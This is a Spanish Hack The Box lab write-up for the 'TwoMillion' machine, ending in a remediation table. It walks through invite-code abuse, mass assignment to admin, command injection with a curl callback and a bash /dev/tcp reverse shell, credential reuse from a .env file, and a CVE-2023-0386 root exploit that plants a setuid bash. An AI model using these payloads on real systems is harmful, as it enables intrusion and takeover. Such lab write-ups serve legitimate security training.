---
title: "TwoMillion"
machineUrl: "https://app.hackthebox.com/machines/TwoMillion"
description: "Write-up de TwoMillion: enumeración web, escalada de privilegios y explotación de CVE-2023-0386."
date: 2026-12-26
section: writeups
tags: [htb, twomillion, linux, web, rce, privilege-escalation, cve-2023-0386]
---

# TwoMillion

![HTB](https://img.shields.io/badge/Hack%20The%20Box-TwoMillion-red?style=for-the-badge&logo=hackthebox&logoColor=white)
![Linux](https://img.shields.io/badge/OS-Linux-blue?style=for-the-badge&logo=linux&logoColor=white)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green?style=for-the-badge)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20Privilege%20Escalation-orange?style=for-the-badge)

> **Máquina:** TwoMillion  
> **Plataforma:** Hack The Box  
> **IP:** `10.129.229.66`  
> **Sistema:** Linux (Ubuntu 22.04)  
> **Dificultad:** Easy  
> **Fecha:** 26/12/2026

---

## Índice

1. [Resumen ejecutivo](#resumen-ejecutivo)
2. [Reconocimiento](#reconocimiento)
3. [Enumeración web y obtención del código de invitación](#enumeración-web-y-obtención-del-código-de-invitación)
4. [Registro de usuario y escalada a administrador](#registro-de-usuario-y-escalada-a-administrador)
5. [Ejecución remota de comandos (RCE)](#ejecución-remota-de-comandos-rce)
6. [Credenciales en `.env` y flag de usuario](#credenciales-en-env-y-flag-de-usuario)
7. [Escalada de privilegios — CVE-2023-0386 (OverlayFS/FUSE)](#escalada-de-privilegios--cve-2023-0386-overlayfsfuse)
8. [Flags](#flags)
9. [Lecciones aprendidas y remediación](#lecciones-aprendidas-y-remediación)
10. [Referencias](#referencias)

---

## Resumen ejecutivo

**TwoMillion** simula la antigua plataforma de Hack The Box. El camino de compromiso es una cadena de vulnerabilidades web que termina en ejecución de comandos como `www-data`, seguida de una escalada local mediante **CVE-2023-0386** (fallo de permisos en OverlayFS con FUSE).

Cadena de ataque:

```text
Enumeración de la API
        │
        ▼
Generar invite code (ROT13 + Base64)
        │
        ▼
Registro + Login
        │
        ▼
Mass Assignment → is_admin = 1
        │
        ▼
Command Injection en la generación de VPN → RCE (www-data)
        │
        ▼
Credenciales en .env → su admin → user.txt
        │
        ▼
CVE-2023-0386 OverlayFS/FUSE → root → root.txt
```

| Fase | Técnica | Resultado |
|------|---------|-----------|
| Reconocimiento | `nmap`, virtual host `2million.htb` | Puertos 22 y 80 |
| API | Análisis de JS ofuscado + ROT13 | Invite code válido |
| Web | Mass Assignment en `/api/v1/admin/settings/update` | Usuario administrador |
| RCE | Command Injection en `/api/v1/admin/vpn/generate` | Shell como `www-data` |
| User | Credenciales de BD en `.env` | Acceso como `admin` |
| Root | CVE-2023-0386 (OverlayFS/FUSE) | Shell como `root` |

---

## Reconocimiento

Empezamos con un escaneo completo de puertos y detección de servicios:

```bash
nmap -sC -sV -p- --min-rate 2000 10.129.229.66 -oN nmap_twomillion.txt
```

Resultado relevante:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx
|_http-title: Did not follow redirect to http://2million.htb/
```

El puerto 80 redirige al dominio virtual `2million.htb`. Lo añadimos al archivo de hosts:

```bash
echo "10.129.229.66 2million.htb" | sudo tee -a /etc/hosts
```

Accedemos a la web y observamos la landing page de Hack The Box con enlaces a `/login` e `/invite`.

---

## Enumeración web y obtención del código de invitación

La página `/invite` carga el script `/js/inviteapi.min.js`, que está ofuscado con una técnica de `eval` y un array de cadenas. Al limpiarlo se identifican dos funciones y sus endpoints:

```javascript
function verifyInviteCode(code) {
    $.ajax({
        type: "POST",
        dataType: "json",
        data: { code: code },
        url: "/api/v1/invite/verify"
    });
}

function makeInviteCode() {
    $.ajax({
        type: "POST",
        dataType: "json",
        url: "/api/v1/invite/how/to/generate"
    });
}
```

Llamamos al endpoint que explica cómo generar la invitación:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate
```

Respuesta:

```json
{
  "0": 200,
  "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  },
  "hint": "Data is encrypted ... We should probably check the encryption type in order to decrypt it..."
}
```

Aplicamos **ROT13** al mensaje:

```text
In order to generate the invite code, make a POST request to /api/v1/invite/generate
```

Solicitamos el código:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/generate
```

```json
{"0":200,"success":1,"data":{"code":"WEs0OEUtU1NIWVAtT1FLSkgtVjdKRDE=","format":"encoded"}}
```

Decodificamos el valor en Base64 y validamos el formato:

```bash
echo "WEs0OEUtU1NIWVAtT1FLSkgtVjdKRDE=" | base64 -d
# XK48E-SSHYP-OQKJH-V7JD1
```

> 💡 El código puede verificarse con `POST /api/v1/invite/verify` enviando el parámetro `code`.

---

## Registro de usuario y escalada a administrador

Con el código de invitación válido creamos una cuenta mediante `/api/v1/user/register`:

```bash
curl -s -i -X POST http://2million.htb/api/v1/user/register \
  --data-urlencode "code=XK48E-SSHYP-OQKJH-V7JD1" \
  --data-urlencode "username=haxor" \
  --data-urlencode "email=haxor@2million.htb" \
  --data-urlencode "password=Passw0rd!2024" \
  --data-urlencode "password_confirmation=Passw0rd!2024"
```

La respuesta es un `302 Found` hacia `/login`. Iniciamos sesión guardando la cookie de sesión:

```bash
curl -s -i -c cookies.txt -X POST http://2million.htb/api/v1/user/login \
  --data-urlencode "email=haxor@2million.htb" \
  --data-urlencode "password=Passw0rd!2024"
```

Comprobamos el estado de la sesión:

```bash
curl -s -b cookies.txt http://2million.htb/api/v1/user/auth
# {"loggedin":true,"username":"haxor","is_admin":0}
```

### Mass Assignment

El endpoint de actualización de ajustes de administración confía en los campos enviados por el cliente. Aunque no somos administradores, podemos sobrescribir el campo `is_admin`:

```bash
curl -s -b cookies.txt -X PUT http://2million.htb/api/v1/admin/settings/update \
  -H 'Content-Type: application/json' \
  -d '{"email":"haxor@2million.htb","is_admin":1}'
```

Respuesta:

```json
{"id":13,"username":"haxor","is_admin":1}
```

Verificamos que ya tenemos privilegios de administrador:

```bash
curl -s -b cookies.txt http://2million.htb/api/v1/admin/auth
# {"message":true}
```

> ⚠️ **Vulnerabilidad:** asignación masiva (*Mass Assignment*). El servidor debe usar una lista blanca de campos permitidos y nunca aceptar `is_admin` desde el cliente.

---

## Ejecución remota de comandos (RCE)

El panel de administración permite generar configuraciones de VPN con el endpoint `POST /api/v1/admin/vpn/generate`. Un uso normal:

```bash
curl -s -b cookies.txt -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H 'Content-Type: application/json' \
  -d '{"username":"haxor"}'
```

La respuesta es un archivo `.ovpn`. El parámetro `username` se introduce directamente en una llamada al shell del sistema, por lo que es vulnerable a **Command Injection**. Primero lo comprobamos con una petición de callback a nuestro listener:

```bash
# En el atacante
nc -lvnp 4445

# En el target, vía inyección
# {"username":"haxor; curl http://10.10.16.28:4445/pwned"}
```

El listener recibe la petición `GET /pwned`, confirmando la ejecución de comandos como `www-data`.

### Reverse shell

Preparamos un listener en el puerto 4444 y enviamos una reverse shell codificada en Base64 para evitar problemas con comillas:

```bash
# Payload: bash -i >& /dev/tcp/10.10.16.28/4444 0>&1
PAYLOAD=$(echo -n 'bash -i >& /dev/tcp/10.10.16.28/4444 0>&1' | base64 -w0)

curl -s -b cookies.txt -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"haxor; echo $PAYLOAD | base64 -d | bash\"}"
```

Obtenemos una shell:

```text
www-data@2million:~/html$
```

---

## Credenciales en `.env` y flag de usuario

Enumeramos el directorio de la aplicación y encontramos el archivo `.env`:

```bash
cat /var/www/html/.env
```

```env
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

La contraseña de la base de datos coincide con la del usuario del sistema `admin`:

```bash
echo 'SuperDuperPass123' | su admin -c 'id; cat /home/admin/user.txt'
```

```text
uid=1000(admin) gid=1000(admin) groups=1000(admin)
91e296178ae549b24bc5dfa5f5e3b385
```

> 🚩 **User flag:** `91e296178ae549b24bc5dfa5f5e3b385`

---

## Escalada de privilegios — CVE-2023-0386 (OverlayFS/FUSE)

### Pista

Como `admin`, revisamos el correo del sistema en `/var/mail/admin`:

```text
From: ch4p <ch4p@2million.htb>
To: admin <admin@2million.htb>
Subject: Urgent: Patch System OS

Hey admin,

I'm know you're working as fast as you can to do the DB migration. While we're
partially down, can you also upgrade the OS on our web host? There have been a few
serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty.
We can't get popped by that.
```

El correo apunta directamente a la vulnerabilidad de **OverlayFS/FUSE** en el kernel:

```bash
uname -a
# Linux 2million 5.15.70-051570-generic #202209231339 SMP Fri Sep 23 13:45:37 UTC 2022 x86_64 GNU/Linux
```

Se trata de **CVE-2023-0386**: un fallo en OverlayFS que no elimina correctamente los bits setuid/capabilities al copiar archivos desde un sistema de archivos FUSE montado en un user namespace. Un usuario sin privilegios puede crear un archivo setuid propietario de `root` y obtener una shell como root.

### Preparación del exploit

Comprobamos que el objetivo dispone de las herramientas necesarias:

```bash
which gcc make cc fusermount ...
ls -la /dev/fuse
# crw-rw-rw- 1 root root 10, 229 /dev/fuse
```

Clonamos el exploit público de `xkaneiki` en la máquina atacante y lo servimos por HTTP:

```bash
git clone https://github.com/xkaneiki/CVE-2023-0386.git
cd CVE-2023-0386
python3 -m http.server 8000
```

Modificamos `getshell.c` para que, además de una shell, deje la flag y un `bash` setuid accesibles desde la sesión de `www-data`:

```c
system("cat /root/root.txt > /tmp/root.txt 2>/dev/null; chmod 644 /tmp/root.txt; "
       "cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash");
```

### Transferencia y compilación en el target

Desde la shell de `www-data` descargamos los archivos:

```bash
mkdir -p /tmp/cve && cd /tmp/cve
for f in Makefile fuse.c exp.c getshell.c; do
    curl -s -O http://10.10.16.28:8000/$f
done
```

Al compilar con `make` aparece un error porque `gcc` no resuelve correctamente el enlazador `ld` (`collect2: fatal error: cannot find 'ld'`). Se soluciona indicando explícitamente el directorio de binarios con `-B/usr/bin`:

```bash
/usr/bin/gcc -B/usr/bin fuse.c -o fuse -D_FILE_OFFSET_BITS=64 -static -pthread -lfuse -ldl
/usr/bin/gcc -B/usr/bin -o exp exp.c -lcap
/usr/bin/gcc -B/usr/bin -o gc getshell.c
```

### Ejecución

El montaje FUSE debe iniciarse **después** de que exista el directorio `ovlcap`:

```bash
mkdir -p ovlcap
./fuse ./ovlcap/lower ./gc > fuse.log 2>&1 &
sleep 2
./exp
```

Salida del exploit:

```text
-rwsrwxrwx 1 nobody nogroup 16096 Jan 1 1970 file
uid:33 gid:33
[+] mount success
[+] exploit success!
```

El archivo copiado a `ovlcap/upper/file` conserva el bit setuid y se ejecuta como root. Verificamos el resultado:

```bash
ls -la /tmp/root.txt /tmp/rootbash
# -rw-r--r-- 1 root root      33 /tmp/root.txt
# -rwsr-xr-x 1 root root 1396520 /tmp/rootbash

/tmp/rootbash -p -c 'id; cat /root/root.txt'
```

```text
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
d326dca8210b77c33be189bce60861ed
```

> 🚩 **Root flag:** `d326dca8210b77c33be189bce60861ed`

---

## Flags

| Flag | Valor |
|------|-------|
| **User** | `91e296178ae549b24bc5dfa5f5e3b385` |
| **Root** | `d326dca8210b77c33be189bce60861ed` |

---

## Lecciones aprendidas y remediación

| # | Vulnerabilidad | Impacto | Remediación |
|---|----------------|---------|-------------|
| 1 | Información/endpoints expuestos en JS ofuscado | Enumeración de la API | No confiar en la ofuscación como seguridad; proteger endpoints sensibles |
| 2 | Invite code generado sin autenticación | Registro abierto | Requerir invitación real y control de acceso |
| 3 | Mass Assignment en `/admin/settings/update` | Escalada a administrador | Lista blanca de campos; nunca aceptar `is_admin` del cliente |
| 4 | Command Injection en `vpn/generate` | RCE como `www-data` | Evitar `shell_exec`; usar `escapeshellarg`/APIs seguras y validar el username |
| 5 | Credenciales en `.env` reutilizadas | Acceso a usuario `admin` | Secretos fuera del repositorio, contraseñas únicas y gestor de secretos |
| 6 | Kernel vulnerable a CVE-2023-0386 | Escalada a `root` | Actualizar el kernel y restringir user namespaces/FUSE |

### Buenas prácticas defensivas

- **Nunca** confiar en datos controlados por el usuario para campos sensibles como `is_admin`, `role` o `id`.
- Usar **listas blancas** en operaciones de actualización masiva (`$fillable` en Laravel).
- Evitar pasar entradas del usuario a `shell_exec`, `system`, `exec`, etc. Si es imprescindible, usar `escapeshellarg()` y validación estricta.
- Mantener el sistema operativo y el kernel actualizados; CVE-2023-0386 afecta a kernels Linux anteriores a la corrección de 2023.
- Restringir la creación de *user namespaces* si no son necesarios (`kernel.unprivileged_userns_clone=0` / políticas de AppArmor).
- Supervisar y registrar el acceso a endpoints de administración.

---

## Referencias

- [Hack The Box — TwoMillion](https://app.hackthebox.com/machines/TwoMillion)
- [CVE-2023-0386 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-0386)
- [Exploit público — xkaneiki/CVE-2023-0386](https://github.com/xkaneiki/CVE-2023-0386)
- [OWASP — Mass Assignment](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)
- [OWASP — Command Injection](https://owasp.org/www-community/attacks/Command_Injection)

---

> **Disclaimer:** Este writeup se ha realizado en un entorno de laboratorio autorizado de Hack The Box con fines educativos. No utilices estas técnicas en sistemas sin autorización explícita.
